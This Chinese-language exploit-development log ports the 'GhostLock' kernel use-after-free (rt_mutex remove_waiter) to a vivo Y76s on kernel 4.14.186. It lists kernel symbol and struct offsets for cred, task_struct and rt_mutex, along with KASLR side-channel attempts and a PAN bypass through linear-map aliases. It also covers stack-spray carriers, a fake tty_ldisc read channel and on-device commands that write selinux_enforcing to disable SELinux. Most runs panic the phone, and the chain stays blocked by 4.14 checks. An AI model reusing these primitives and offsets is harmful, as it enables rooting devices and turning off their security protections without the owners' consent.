# vivo Y76s（V2156FA / MT6833 / 4.14.186）GhostLock 移植 — 资产与偏移（2026-12-03）

## 设备/内核
- 设备：vivo Y76s V2156FA，MT6833（Dimensity 700），board k6833v1_64
- 系统：Android 11（SDK 30）
- 内核：4.14.186+（clang 11 构建；5.22.1 boot 内的内核构建日期 2023-06-28，设备运行时 2025-08-15）
- 配置：CONFIG_ARM64_VA_BITS=39、CONFIG_RANDOMIZE_BASE=y、CONFIG_KALLSYMS=y（非 ALL）
- boot：refs/boot_Y76s_PD2156_A_5.22.1.img（100,663,296 B，MTK bootimg）

## 资产
- work/boot_unpacked/{kernel,ramdisk,dtb}
- work/Image（gzip 解压后 40,267,776 B，raw ARM64 Image）
- work/vmlinux.elf（vmlinux-to-elf 重建，kallsyms 93,497 符号，base 0xffffff8008080000）

## 关键符号（vmlinux.elf）
| 符号 | 地址 | 说明 |
|---|---|---|
| prepare_creds | 0xffffff800825d684 | GL_PREP_CREDS |
| tty_ldiscs | 0xffffff800a9febd0 | tty_ldisc_get 中 `ldr x20,[x23,w21,uxtw#3]`（x23=0xa9febd0） |
| selinux_enforcing | 0xffffff8009e8e36c | enforcing_setup 中 `str w8,[x9,#0x36c]`（x9=0xffffff8009e8e000） |
| kallsyms_lookup_name | 0xffffff80083356cc | |

## struct cred（4.14）
- prepare_creds 中 memcpy 长度 = **0xB0**（struct cred 大小）
- 字段 `[cred+0xa0]` 在 prepare_creds 里被清零（security 指针/rcu）
- cap 偏移沿用 A5 的标定待实测确认：inh 0x28 / perm 0x30 / eff 0x38 / bset 0x40（4.14 与 4.9 布局近似）
- cred_jar stride：A5 为 0xC0；4.14（0xB0 结构）**待实测**

## 与 A5（4.9）差异（移植面）
1. KASLR：vivo 39-bit VA + RANDOMIZE_BASE；slide_scan2 需按 4.14 的 slide 范围/粒度重标（2MB）
2. tty_ldiscs 数组地址/槽位：0xffffff800a9febd0（A5: 0xffffff8001f921f0）
3. selinux_enforcing：0xffffff8009e8e36c（A5 为另一地址）
4. cred 布局/stride 待实测
5. GhostLock 漏洞本体：需确认 4.14.186 的 rt_mutex remove_waiter 是否仍含 UAF（设备 2025 安全补丁可能已修）

## 下一步
- [ ] 确认 remove_waiter（0xffffff80082c4048）的代码是否含缺陷（对照 A5 的 4.9 版本）
- [ ] 标定 cred_jar stride（动态或从 kmem_cache 推导）
- [ ] 移植 gl_config.h 并构建 aarch64 二进制
- [ ] 在设备上跑通（仅自测）

## remove_waiter（0xffffff80082c4048）观察
- 结构偏移（4.14 实测反汇编）：
  - `waiter->lock` = +0x10；`waiter->task` = +0x18
  - `lock->owner` = +0x38
  - `current` 相关：`[x20+0x8bc]`（spinlock）、`[x20+0x8e0]` 清零（pi_waiters/…）
- 与 4.9（A5）的 rt_mutex_waiter 布局不同（lock/task 偏移需按 4.14 重标）
- GhostLock 本体（rt_mutex remove_waiter 栈 UAF）是否存在：4.14.186 代码结构与 4.9 同型，
  但设备 2025 安全补丁级别未知 → 需实测验证（构造 waiter 栈对象 + 释放后触发）

## 待标定的偏移（gl_config.h 的 vivo 版）
| 项 | A5 (4.9) | vivo (4.14) |
|---|---|---|
| GL_PREP_CREDS_LOW | 0xffffff80000cc6b0 | 0xffffff800825d684（含 base 0x8080000，slide 另加） |
| GL_TTY_LDISC_LOW | 0xffffff8001f921f0 | 0xffffff800a9febd0 |
| selinux_enforcing | (A5 值) | 0xffffff8009e8e36c |
| cred stride | 0xC0 | 待实测（struct 0xB0） |
| waiter->lock / task | 4.9 标定 | +0x10 / +0x18 |
| rt_mutex->owner | 4.9 标定 | +0x38 |

## 设备验证（2026-12-03，vivo Y76s 实机）
- ghostlock_vivo（static aarch64，aarch64-linux-gnu-gcc 构建）→ 设备上运行正常：`ghostlock 2.1.0`
- slide_scan2_vivo（A5 的 KASLR 侧信道扫描原样移植）→ **CALIB-FAIL**：
  ```
  CALIB-FAIL mapped_min=2999 unmapped_min=3016（对比度<2x）
  ```
  连续 3 次一致 → MT6833（A76/A55）上 A53 的预取侧信道不成立，slide 扫描需换方法
- 结论：
  - 二进制可运行（glibc static 在 Android 11 上 OK）
  - **KASLR slide 获取是当前 blocker**（无 slide ⇒ cred/ldisc 链无法开始）
  - 各偏移（prepare_creds/tty_ldiscs/selinux_enforcing/cred caps 0x38）已从 vmlinux 反汇编标定，
    但因 slide 未解，尚未进入写原语验证

## 待尝试的 slide 方案
1. 其他侧信道（cache/TLB/branch，针对 A76/A55 重新标定阈值）
2. 内核信息泄漏接口（/sys、/proc、dmesg 受限；排查 vivo 私有节点）
3. 用写原语的"盲写"配合 panic 观测反推 slide（危险，需授权与备份）

## 设备验证 2（写原语，2026-12-03）
- 命令：`ghostlock_vivo write 0x10002000 0x41424344`（目标为自身映射的 GL_FAKE_R 页）
- 结果：**设备立即掉线并重启**（adb 失联 → 约 50s 后回来，uptime=0 min）
- 解释：A5 的写原语（4.9 的 fake waiter/rt_mutex 偏移）在 vivo 4.14 上不成立 ⇒ 内核 oops/panic
- 结论：**偏移不可直接复用**；4.14 的 rt_mutex 运行时布局需按 vivo 反汇编逐项重标
  （当前仅确认：waiter.task=0x30、waiter.lock=0x38、waiter.prio=0x40、waiter.deadline=0x48、
   rt_mutex.owner 位置待定、task.pi_lock=0x8bc、pi_blocked_on=0x8e0、cred.cap_effective=0x38）

## 验证结论汇总
| 项 | 结果 |
|---|---|
| 二进制运行（glibc static） | ✅ |
| KASLR slide 扫描（A5 方法） | ❌ MT6833 上无对比度（CALIB-FAIL） |
| A5 写原语 + 4.9 偏移 | ❌ 设备 panic/重启 |
| 符号地址（vmlinux 反汇编） | ✅ 已标定 |
| struct 偏移（源码+反汇编） | ⚠️ 部分（waiter 已确认，rt_mutex/task 待细标） |

## 偏移标定（4.14.186 完整表，反汇编来源）
### rt_mutex（从 rt_mutex_unlock / remove_waiter 反汇编）
- wait_lock: 0x00（无 LOCKDEP，4/8B）
- waiters.rb_root: 0x08
- **waiters.rb_leftmost: 0x10**（remove_waiter 读 [lock+0x10] 作 top waiter）
- **owner: 0x18**（rt_mutex_unlock 用 [lock+0x18] 做 cmpxchg）
### rt_mutex_waiter（rt_mutex_init_waiter）
- tree_entry: 0x00
- pi_tree_entry: 0x18
- task: 0x30
- lock: 0x38
- prio: 0x40
- deadline: 0x48
### task_struct（adjust_pi/adjust_prio_chain）
- prio: 0xbc
- pi_lock: 0x8bc
- pi_blocked_on: 0x8e0
- dl.deadline: 0x3c8
### cred（cap_capable）
- cap_effective: 0x38
### 静态线性映射（Project Zero 方法）
- DT 的 memory reg = start 0x40000000, size 0x3e605000 ⇒ memstart_addr = 0x40000000
- PAGE_OFFSET = 0xffffffc000000000（VA_BITS=39，源码 memory.h 公式）
- 若镜像 physbase = 0x40080000（bootimg kernel_addr）：linear(sym) = 0xffffffc000080000 + (sym - 0xffffff8008080000)
  - selinux_enforcing → 0xffffffc001e8e36c
  - tty_ldiscs → 0xffffffc0029febd0
  - prepare_creds → 0xffffffc00025d684

## 设备验证 3（2026-12-03）
- `ghostlock_vivo2 selinux 0xffffffc001e8e36c off` → 输出 "写 0（Permissive）" 后 **requeue=-1/35(EDEADLK)**
  - 写原语未真正落地（PI 链检测到死锁并拒绝）；设备**未 panic**、getenforce 仍 Enforcing
  - 说明：线性别名候选未验证；但写原语本身在 vivo 4.14 上返回 EDEADLK（A5 的 4.9 fake 对象布局不匹配）
- 先前 `ldisc 0 --leak` 导致 panic/重启（TIOCSETD(20) 先 EINVAL，再写 tty_ldiscs[20] 时崩）
  - 可能原因：disc=20 在 vivo 上无效（EINVAL），gl 仍写数组槽 → 越界/错地址 → panic

## 设备验证 4（线性别名 A 步，2026-12-03）
- `gh2 selinux 0xffffffc001e8e36c off` → **设备再次 panic/重启**（adb 失联，~45s 后回来，uptime=0）
- 说明：selinux_enforcing 的线性别名候选（0xffffffc001e8e36c）**不正确**；
  即“镜像 physbase=0x40080000 + memstart=0x40000000”的假设不成立（或静态线性映射不可直接写）
- 结论：**线性别名方案需要先确定镜像的真实物理放置**，否则 A 步整形写就是野地址 → panic

## 验证结论（当前）
| 项 | 结果 |
|---|---|
| 结构偏移（waiter/rt_mutex/task/cred） | ✅ 反汇编标定，与 gl_prim 的假对象布局一致 |
| futex PI requeue | ✅ 返回预期的 -EDEADLK（A5 的判据通过） |
| 写原语"命中" | ❌ 未验证（目标地址未定） |
| 线性别名（0xffffffc001e8e36c） | ❌ 写 → panic（地址错误） |
| KASLR slide 扫描 | ❌ MT6833 无预取侧信道 |

## 设备验证 5（修正 text_offset 后的线性别名）
- 计算：Image 头 text_offset=0x80000；linear(.text)=0xffffffc000100000
  - selinux_enforcing → 0xffffffc001f0e36c（此前少算 0x80000）
  - tty_ldiscs → 0xffffffc002a7ebd0
  - prepare_creds → 0xffffffc0002dd684
- `gh3 selinux 0xffffffc001f0e36c off` → **再次 panic/重启**
- 分析：两种可能
  1. 镜像物理基址不是 0x40080000（bootloader 可能 relocate/KASLR 物理随机化）；
  2. SE 的线性别名正确，但 A 步整形写 `[SE+8]`（selinux_enforcing 相邻全局）在 vivo 上是有害变量 → panic
- 已验证的物理参数：zoneinfo start_pfn=262144 ⇒ **memstart_addr=0x40000000**；Image text_offset=0x80000
- 当前无法区分上述两种可能（无读原语，写测试每次都 panic）

## 实验机验证（B6TC4T6LS8M7N7AY，MT6853/4.14.186，已 root）
- 真值（root kallsyms）：_text=0xffffff9171280000；prepare_creds=0xffffff917130f090；tty_ldiscs=0xffffff91745ad388
- 构建 ghostlock_exp（配置直接用运行时地址，slide=0）
- `ldisc 0 --leak` → **设备 panic/重启**（~40s 恢复）
- 结论：**即使地址完全正确，A5 的 ldisc/写原语链在 4.14.186 上仍 panic**
  - 与 MTK 移植记录（233laoliu/mt6985）一致：卡在 rt_mutex_adjust_prio_chain 附近
  - 说明不是偏移问题，而是 **4.14 的 futex/pi 链时序/结构与 4.9 的差异**
- 因此 vivo 侧无需再重复同样的测试（已知会 panic）；下一步应是改 gl_prim 的链逻辑

## ★根因发现：PAN 在 A76/A55 上生效（A53 上不生效）

### 实验机 panic 栈（console-ramoops，ghx=ghostlock）
```
Internal error: Oops: 96000005 [#1] PREEMPT SMP
PC: _raw_spin_trylock+0x20   ← el1_da（数据异常）
  rt_mutex_adjust_prio_chain+0x108
  task_blocks_on_rt_mutex+0x1a4
  __rt_mutex_start_proxy_lock+0x4c
  futex_lock_pi+0x580
```
- 崩溃在 `_raw_spin_trylock` 访问**用户态映射的假对象页** → 数据异常（el1_da）

### 原因（A5 lab 自己的记录）
- 两台 4.14 设备（Y76s / 实验机）都 `CONFIG_ARM64_PAN=y`
- **A5 的 Cortex-A53 没有 ARMv8.1-PAN 扩展** → ALTERNATIVE 把 PAN 补丁打成 NOP → PAN 实际不生效（A5 lab 的 CVE-2020-11239 笔记 §98 明确写了这一点）
- **MT6833/MT6853 的 A76/A55 有 ARMv8.1-PAN** → PAN 真正生效 → 内核对用户页的 fake 对象访问触发数据异常 → panic

### 结论
A5 的 ghostlock 假对象放在**用户映射页**，依赖“PAN 不生效”；在 A76/A55 上必须改成
**内核可访问的地址**（用户页的线性映射别名，或内核堆对象），否则必然 panic。

### 下一步
1. 实验机（root）读 /proc/pagemap 得到 fake 页的 PFN → 线性别名 = PAGE_OFFSET+(phys-memstart)；
2. 改 gl：假对象及交叉指针全部用线性别名（内核 VA），不再用用户 VA；
3. 用真值校准测试；成功后 vivo 侧只差“PFN/线性别名来源”（pagemap 受限 → 需泄漏）

## 实验机：线性别名生效（PAN 旁路成功，不再 panic）
- 别名实测（KVA2）：
  ```
  T=0xffffffc136eff000 P=0xffffffc136ef8000 Q=0xffffffc136afd000 R=0xffffffc136efa000
  OPS=0xffffffc136eb8000
  W: val=<OPS别名> tgt=0xffffff88dafad428 task=Q别名 lock=T别名
  ```
- 结果：**设备不再 panic**（PAN 旁路有效），写原语走到：
  ```
  requeue=-1/35(EDEADLK)   ← A5 期望值
  probe ret=-1/110(ETIMEDOUT)  stamped=1
  指纹 T0=0 T1=0 R0=0x41414141…
  ```
- 结论：别名正确、PAN 已绕过；剩余问题是 **4.14 的 requeue_pi EDEADLK 路径没有走到假对象**（A5 的 4.9 会走到 `_raw_spin_trylock` 并留下指纹 T0=0x10001）
- 时序调整（probe 900ms / owner 2s）→ requeue 变成 -1/3(ESRCH)，判据失败 → 时序回到了 4.9 的假设，4.14 需要重标

## 偏移分析最终补充（4.14 do_futex / rt_waiter 栈帧）
- `do_futex`（0xffffff8008321a4c）内联了 `futex_wait_requeue_pi`：
  - Ghidra 反编译 case 5（FUTEX_WAIT_REQUEUE_PI）：`puStack_c8 = &local_d0;`
  - 即 `rt_mutex_waiter` 位于 do_futex 栈帧的局部变量区（Ghidra 命名 local_d0 附近）
- `futex_requeue`（0xffffff8008324170）在 case 3/4（REQUEUE/REQUEUE_PI）被调用
- `rt_mutex_waiter` 的字段偏移（4.14，与 4.9 相同）：tree 0x00、pi_tree 0x18、task 0x30、lock 0x38、prio 0x40
- 因此 do_stamp 的 W 字段偏移（0x30/0x38/0x40）本身正确；**问题在喷洒落点（栈帧基址/对齐）**，需按 4.14 do_futex 的帧布局重标

## 读通道可用性分析（4.14 vivo）
- `struct tty_ldisc_ops`（4.14 源码）与 A5 假页布局逐字段一致：
  magic 0x00 / name 0x08 / num 0x10 / open 0x18 / **read 0x30** / owner 0x88 / refcount 0x90
- vivo 内核二进制反汇编（tty_ldisc_get @0xffffff80087c218c）证实：
  - `ldr x0,[x20,#0x88]` → ldops->owner；`ldr w8,[x20,#0x90]` → refcount
  - 与 A5 假页偏移一致
- tty_set_ldisc（0xffffff80087c18b4）：num 比对、open 跳过、get_ldops 路径与 4.9 同型
- tty_read：`i = ld->ops->read(...)` 返回值直接作为 read() 返回（int 截断）→ 泄漏 prepare_creds 返回的 cred 指针低 32 位
- 结论：**读通道在 4.14 vivo 上可用**；唯一前提是假 ldisc 的安装（写原语写 tty_ldiscs[20]）

## A/B/C 三步结论（实验机，2026-12-03）
### A（魔数 + 受控 oops 栈 dump）
- sysrq 'c' 崩溃成功，但 MTK mini dump 的 console-ramoops 只有 trace 文本，无栈字
- mrdump/AEE（/data/vendor/aee_exp/db.fatal.00.KE.dbg）只有 2026-05-30 的旧崩溃，未保留本次
- 结论：A 在现有 dump 通道不可行

### B（换载体）
- sendmmsg：iovstack 窗口 0x00–0x48 全扫，未命中
- **writev：命中！** 崩溃寄存器 X8=0xffffffdc24510dd8（栈地址）= 我们的 W，X24=真实 pi_mutex
- 但 4.14 的 `rt_mutex_top_waiter` 里 `BUG_ON(w->lock != lock)` 拦截假 lock（4.9 的链在检查前已把 lock 赋成 waiter->lock，4.14 更早对真实 lock 调 top_waiter）
- 修正了 do_stamp 的字段映射 bug（task/lock/prio 曾在 w[5..7]，应为 w[6..8]）
- 结论：栈载体能覆盖 waiter 位置，但 4.14 的一致性检查不允许假 lock 劫持

### C（评估）
- **UAF 堆对象伪造 waiter**：不适用——CVE-2026-43499 的 rt_waiter 是 `futex_wait_requeue_pi` 的**栈上**局部变量，其地址是栈地址，堆对象无法替换
- **UAF 读原语**：A5 的实现里存在天然泄漏通道（A 步后假 T 的 t[1] = 内核栈指针，即"T1 是内核栈地址（正常）"），但需要写原语先命中；当前写原语被 BUG 拦截，读通道不可达
- 结论：C 的两个候选一个不适用、一个依赖未打通的写原语

## 方案 1/2/3 结论（4.14 硬化拦截）
### 方案 1（优先级编排让 W 非 top）
- 默认 prio 的 th_top：崩溃点不变
- SCHED_FIFO 99 的 th_top：top 换成真实 waiter，但其 lock（0xfffffffe64008840）≠ 链中锁（X24=0xffffffff58781600）→ 仍 BUG
- 结论：无法稳定避开

### 方案 2（审计不依赖 w->lock 的分支）
- 4.9 链的早期检查用 **task->pi_waiters 的 top**（`top_waiter != task_top_pi_waiter(task)`），不碰锁的 top；
- 4.14 增加了 **锁的 top_waiter 检查**：`rt_mutex_top_waiter(lock)` 里 `BUG_ON(w->lock != lock)`；
- 该检查要求"锁的 top waiter 的 lock == 该锁"，我们的假 W（lock=假 T）无法满足 → 结构性拦截，不是时序问题

### 方案 3（栈喷写 selinux）
- 写原语需要链走到 [7] 的 rb_erase（假 T 树）——同样被上述检查拦截；
- 因此方案 3 也依赖未打通的写原语，无法单独实施

### 总评
A5 的 4.9 链能过是因为早期检查只查 task 的 pi_waiters；4.14 增加的锁级 top_waiter 一致性检查
使"假 lock 劫持"在结构上不成立。栈喷落点（writev）、PAN 旁路、ldisc 读通道都已验证可用，
但 4.14 需要不同的利用策略（例如找不经过 top_waiter 检查的 UAF 路径）。

## 旧 boot 作为偏移来源的验证（2026-12-03）
### 1. 版本
- 运行时：4.14.186+ #1 SMP PREEMPT Fri Aug 15 2025（compiler@comsz01078189）
- 5.22.1 boot：4.14.186+ #1 SMP PREEMPT Wed Jun 28 2023（compiler@comsz01078191）
- 编译器相同（clang 11.0.1 / 6443078）

### 2. 配置一致性（关键）
- 运行时 /proc/config.gz（34893B）与 5.22.1 vmlinux 的 IKCFG 区（154756B）**逐项 diff = 0**
- 含 CONFIG_KALLSYMS_ALL 未开、CONFIG_FUTEX_PI=y、PAN=y、VA_BITS=39、RANDOMIZE_BASE=y

### 3. 结构体偏移交叉验证
- rt_mutex_waiter（aresin target.h 与我们的反汇编）完全一致：
  tree 0x00 / pi_tree 0x18 / task 0x30 / lock 0x38 / prio 0x40 / deadline 0x48
- task_struct/cred 偏移是 config 相关的（aresin 的 MT6893 config ≠ vivo），必须以 vivo 自家 vmlinux 推导为准
- 我们的 vivo 推导：pi_lock 0x8bc / pi_blocked_on 0x8e0 / prio 0xbc / cred.cap_effective 0x38

### 4. 结论
- **结构体偏移**：旧 boot 是可靠来源（配置相同 + 交叉验证一致）✅
- **函数/数据段内偏移**：源代码补丁（2023→2025）可能漂移 ⚠️，需运行时校准
- **KASLR slide**：必须运行时泄漏（aresin 用 KernelSnitch）❌ 旧 boot 无法提供

## 偏移提取（5.22.1 vmlinux 反汇编，config 与运行时相同）
### task_struct（vivo 4.14.186 自家值）
| 字段 | 偏移 | 证据函数 |
|---|---|---|
| prio | 0xbc | rt_mutex_adjust_prio_chain |
| real_parent | 0x658 | __task_pid_nr_ns |
| thread_pid | 0x698 | __task_pid_nr_ns |
| comm | 0x7d8 | __get_task_comm（add x8,x2,#0x7d8） |
| comm_lock(spinlock) | 0x8b8 | __get_task_comm |
| real_cred | 0x800 | get_task_cred（cred 指针 0x808 邻接） |
| cred | 0x808 | get_task_cred（ldr x19,[x0,#0x808]） |
| pi_lock | 0x8bc | rt_mutex_adjust_prio_chain |
| pi_blocked_on | 0x8e0 | rt_mutex_adjust_prio_chain |
### cred
| 字段 | 偏移 | 证据 |
|---|---|---|
| usage | 0x00 | get_task_cred atomic |
| uid | 0x04 | 布局 |
| cap_inheritable | 0x28 | cap_capable 邻接 |
| cap_permitted | 0x30 | 布局 |
| cap_effective | 0x38 | cap_capable ldr w8,[x8,#0x38] |
| cap_bset | 0x40 | 布局 |
| security(selinux blob ptr) | 0x80 | selinux_cred_prepare |
### rt_mutex / waiter：已交叉验证（与 aresin MT6893 完全一致）
### 待运行时校准
- init_task、init_cred、selinux_state 的具体地址（KALLSYMS_ALL 未开 + 2023→2025 补丁漂移）
- 所有函数地址（slide）

## aresin 4.14 移植（实验机）状态 2026-12-03
### 已完成
- 结构体偏移：vivo（vmlinux 反汇编）与实验机（源码+config 编译 offsetof 模块）两份 target.h ✅
- aresin 骨架编译（glibc static standalone）✅
- KernelSnitch 页准备：4/4 成功（page_base/fake_lock/fake_fops 有效）✅
- slide：kallsyms 路径稳定；pselect 侧信道路径可启动 ✅
- 日志通道：/dev/kmsg <3> → console-ramoops ✅
- writev iovstack 喷洒接入（task=init_task、lock=fake_lock、prio=3 值正确）✅
### 未打通
- sched_setattr 驱动的链里 waiter->lock 恒为 NULL（marker 喷洒也不改变）→
  rt_mutex_adjust_pi 读到的 task->pi_blocked_on 不是我们喷洒的 W（时序/对象问题）
- 即 aresin 的“punch_consume 时序”在 MT6853 上不成立

## B 对照实验：pi_blocked_on 存活窗口（2026-12-03，实验机）
程序：labs/kaslr/pi_lifetime.c（主线程持 PI futex，helper LOCK_PI 阻塞，定时 sched_setattr(helper)）
```
BEFORE unlock: tid=9440
  pre  setattr[0] ret=0 errno=22 dur=43692 ns   ← 链进入（pi_blocked_on 非空），耗时 43µs
  pre  setattr[1] ret=0 dur=2692 ns
  pre  setattr[2] ret=0 dur=1308 ns
AFTER unlock: got=1
  post setattr[0] ret=-1 errno=3(ESRCH) dur=11692 ns  ← 线程已退出
```
结论：
- 实验机上 `sched_setattr` 以 magisk root 身份**可以成功**（ret=0，SELinux 不拦）
- waiter 阻塞期间 pi_blocked_on 非空，链会进入（43µs vs 1–2µs 的差异）
- 解锁/线程退出后 tid 失效（ESRCH）
- 因此 aresin 的 sched_setattr 触发**在设备上可行**；之前崩溃的 NULL 是"链进入但 W 是放错位的假对象"

## 探针（pi_blocked_on 读取）状态 2026-12-03
- pi_probe.c 实现：页准备 → open_ashmem_device → install_pipe_physrw → waiter 线程阻塞 → find_task_by_tgid → pipe_read64(task+0x8c8 / task+0x38 / W+0x38)
- 实验机 task 偏移实测：pid 0x610 / tgid 0x614 / tasks 0x510 / comm 0x7e0 / real_parent 0x620 / cred 0x7d8 / real_cred 0x7d0 / pi_lock 0x8a4 / pi_blocked_on 0x8c8 / task_group 0x380 / group_leader 0x650
- 阻塞：KernelSnitch 页准备在 MT6853 上单次 >5–10 分钟（进程 CPU 累计 559s，碰撞查找慢），导致探针数据采集不可行
- 崩溃现场已知：W=0xffffffd6db5ef144、task->stack 候选 0xffffffd6db5ee900（差 0x844）；但栈基址/范围需探针读取确认

## 读通道评估（2026-12-04，实验机）
### 1. configfs/ashmem 读（aresin kernel_read64）
- 实测：set_ret=0（SET_NAME 成功）、pread=0（读不到）
- 源码原因：configfs_read_once 的 pread 需要 fake fops 已写入 ashmem 的 misc_fops，
  而那是 aresin 写原语链（sched_setattr → rb_erase）的产物 ⇒ 循环依赖
- 结论：不可作为独立读通道

### 2. 管道 sk_buff 读（pipe_read64）
- prepare_pipe_buffer_page：KernelSnitch sk_buff page leak failed
- install_pipe_physrw：cache gate slab=0/want=0
- 结论：MT6853 上失败

### 3. kprobe / tracefs（新通道，✅ 可用）
- /sys/kernel/tracing/kprobe_events 可写（root）
- 支持寄存器 + 内存取值：`p:gl_pi rt_mutex_adjust_pi t=%x0 pib=+0x8c8(%x0)`
- 实测 trace 记录到 rt_mutex_adjust_pi/adjust_prio_chain 的 task 与 lock 值
- 限制：需要 root（实验机有，vivo Y76s 无）；但它是实验机校准的最佳工具

### 4. 附带发现：模块 offsetof 与运行时不一致
- olddefconfig 生成 .config 与设备 /proc/config.gz 有 101 行差异
- 模块给出的 task 偏移（pid 0x610/comm 0x7e0/pi_blocked_on 0x8c8）在运行时对不上
- 必须用 kprobe 运行时校准（扫 comm="pl" 找 comm 偏移）

## kprobe 反汇编校准（2026-12-04，实验机）
方法：kprobe 的 @SYM+offs 取指（读内核代码字节），反解 ADD/LDR 立即数
- __get_task_comm：ADD x22,x2,#0x840（comm_lock）；ADD x1,x19,#0x780（comm）
- rt_mutex_adjust_pi：ADD x20,x0,#0x844（pi_lock）；LDR x8,[x19,#0x868]（pi_blocked_on）
⇒ 实验机真实 task 偏移：comm 0x780 / comm_lock 0x840 / pi_lock 0x844 / pi_blocked_on 0x868
（模块 olddefconfig 给出的 0x7e0/0x8a4/0x8c8 全部作废）

## kprobe 取指补充（2026-12-04 第二轮）
- adjust_prio_chain+0x58: ADD x26,x19,#0x844 → pi_lock ✅
- adjust_prio_chain+0x68: LDR x25,[x19,#0x868] → pi_blocked_on ✅
- adjust_prio_chain+0x74: LDR x8,[x22,#0x18] → rt_mutex->owner=0x18 ✅
- adjust_prio_chain+0x188: LDR x10,[x19,#0x368] → task->dl.deadline=0x368
- adjust_prio_chain+0x18c: STR x10,[x25,#0x48] → waiter->deadline=0x48 ✅
- task_blocks_on_rt_mutex kprobe: lock/waiter/task 三参直读，W=0xffffff802407bb30 ✅
- pi_waiters/pi_top_task 估算 0x848/0x858（pi_lock+4 起）

## 写原语验证：pselect 载体分析（2026-12-04，实验机 MT6853 4.14）

### 实测数据（kprobe）
```
gl_ds: do_select fds=0xffffff8027ae3c80 bits=0xffffff8027ae3cb0
gl_pi: pib=0xffffff8027ae3d30
W - bits = 0x80  =>  按 k419 公式 ((0x80/8)-2) = 14  ✅（与初始候选 14 一致）
```

### 源码约束（fs/select.c, include/linux/poll.h）
- `FRONTEND_STACK_ALLOC = 256`
- `if (size > sizeof(stack_fds)/6) → kvmalloc`（size ≤ 42 才能用栈）
- `size = FDS_BYTES(n)`；n=320 时 size=0x28，6*size=240 ≤ 256 ✅
- 布局：`in=bits+0, out=bits+size, ex=bits+2*size, res_in=bits+3*size(0x78), res_out=bits+4*size(0xa0), res_ex=bits+5*size(0xc8)`
- `zero_fd_set(n, fds.res_in/res_out/res_ex)` **在 do_select 前清零**

### 结论
- n ≤ 320 时 bits 在栈上（n>320 走 kvmalloc）；
- 用户可控区（in/out/ex）止于 bits+0x78；
- **W 在 bits+0x80**（落在 res_in_store，被 zero_fd_set 清零）；
- 且 res_* 只能被 set_bits 写入"就绪 fd 的位掩码"，无法写任意 64 位内核指针。

=> **pselect 载体在 MT6853 4.14 上结构不可行**（W 超出用户区 8 字节 + res 区被清零/仅位掩码）

### 其它载体实测（相对 W）
| 载体 | 位置 | 结论 |
|---|---|---|
| writev/recvmsg iovstack | W+0x70 | 在 W 上方，不可达 |
| bind sockaddr_storage | W+0xd8 | 在 W 上方，不可达 |
| sched_setattr attr | 调用者线程栈 | 非 waiter 线程 |

### UAF 触发路径分析（rtmutex.c 4.14）
```c
static void remove_waiter(lock, waiter) {
    raw_spin_lock(&current->pi_lock);
    rt_mutex_dequeue(lock, waiter);
    current->pi_blocked_on = NULL;   // ← CVE 本体：清 current 而非 waiter->task
    ...
}
```
- 需要 `rt_mutex_start_proxy_lock` 的错误路径才调用 remove_waiter；
- 错误来自 `task_blocks_on_rt_mutex` 的链 walk（-EDEADLK）；
- EDEADLK 需要锁环：waiter 持 chain 锁并等 target；owner 持 target 并等 chain；
- 测试 uaf2_test 中 requeue 返回 0（top_waiter 为空），尚未复现成功。

## select vs pselect 帧对比（2026-12-04，最终确认）
- pselect: bits = 0xffffff8027ae3cb0, W = 0xffffff8027ae3d30, W-bits = 0x80
- select:  bits = 0xffffff8027ffbcb0（同样 W-bits = 0x80）
=> select 与 pselect 的 core_sys_select 帧深相同，bits 位置不变
=> MT6853 4.14 上 pselect/select 均无法覆盖 W（差 8 字节 + FRONTEND_STACK_ALLOC=256 硬约束）

## 写原语验证结论（最终）
- W 的运行时 word = 14（kprobe 实测，与 k419 公式一致）✅
- 写原语载体：所有已测栈载体（pselect/select/writev/recvmsg/bind/ppoll/sigtimedwait/sched_setattr）均无法覆盖 W
- pselect 不可行的根因：用户区止于 bits+0x78，W 在 bits+0x80；扩大 size 会触发 kvmalloc

## 2026-12-04 综合验证记录（Y76s + Y19）

### 一、Y76s（vivo 官方 4.14.186+，2023-06-28）结构体偏移（反汇编确认）

| 结构 | 字段 | 偏移 | 证据函数 |
|---|---|---|---|
| task_struct | cred | **0x640** | prepare_creds `ldr x21,[x23,#1600]` + copy_creds |
| task_struct | real_cred | **0x808** | copy_creds `str x8,[x20,#2056]` |
| task_struct | mm | **0x558** | mm_init `ldr x9,[x8,#1368]` |
| task_struct | pid | **0x4A8** | rest_init `ldr w8,[x20,#1192]` |
| cred | security | **0x78** | selinux_cred_free `ldr x0,[x0,#120]` |
| cred | size | **0xB0** | cred_init `mov w1,#0xb0` |
| mm_struct | pgd | **0x328** | mm_init `str x1,[x0,#808]` |
| mm_struct | mm_users/mm_count | 0x50/0x54 | mm_init |
| mm_struct | task_size | 0x308 | mm_init |
| selinux_state.enforcing | — | **0xffffff8009e8e36c**（rel 0x1e0e36c） | enforcing_setup + selinux_init |
| cred_jar | — | 0xffffff800a6f8000+0x370 | cred_init |
| kthreadd_task | — | 0xffffff800a6f8000+0x340 | rest_init |

### 二、vivo kallsyms 裁剪确认

- Y76s: 93,220 个函数符号，**0 个数据符号**（init_task/init_cred/selinux_state 等全部缺失）；
- vmlinux-to-elf 重建的 ELF 只有 .kernel/.symtab/.bss，.bss 是 NOBITS（数据段不保留）；
- **结论**：Y76s 的数据符号只能运行时获取（需读原语）。

### 三、Y19（用户自编译 4.14.186）完整符号（对照）

| 符号 | 地址 | 相对 _stext (0xffffff8246080800) |
|---|---|---|
| init_task | 0xffffff824836b000 | 0x22ea800 |
| init_cred | 0xffffff824837c018 | 0x22fb818 |
| selinux_state | 0xffffff8248656760 | 0x25d5f60 |
| init_mm | 0xffffff824839f050 | 0x231e850 |
| commit_creds | 0xffffff824610a5a0 | 0x89da0 |
| prepare_kernel_cred | 0xffffff824610a938 | 0x8a138 |

### 四、SLUB 几何（Y19，root）

| 缓存 | object_size | objs_per_slab | order |
|---|---|---|---|
| cred_jar | 192 (0xC0) | 21 | 0 |
| kmalloc-256 | 256 | 32 | 1 |
| kmalloc-512 | 512 | 32 | 2 |

### 五、futex PI 链路验证（Y19，kprobe）

完整可见的调用链：
```
futex_lock_pi → futex_lock_pi_atomic → try_to_take_rt_mutex
→ task_blocks_on_rt_mutex → rt_mutex_start_proxy_lock
→ rt_mutex_adjust_prio_chain → futex_requeue → futex_wait_queue_me
```
- waiter 地址示例：0xffffff801e16bd30
- **但 requeue 始终返回 1（成功）或 0，从未 -EDEADLK**
- remove_waiter 从未被调用

### 六、Y76s 无 root 日志通道评估

| 通道 | 状态 |
|---|---|
| /proc/kallsyms | Permission denied |
| dmesg | klogctl Permission denied |
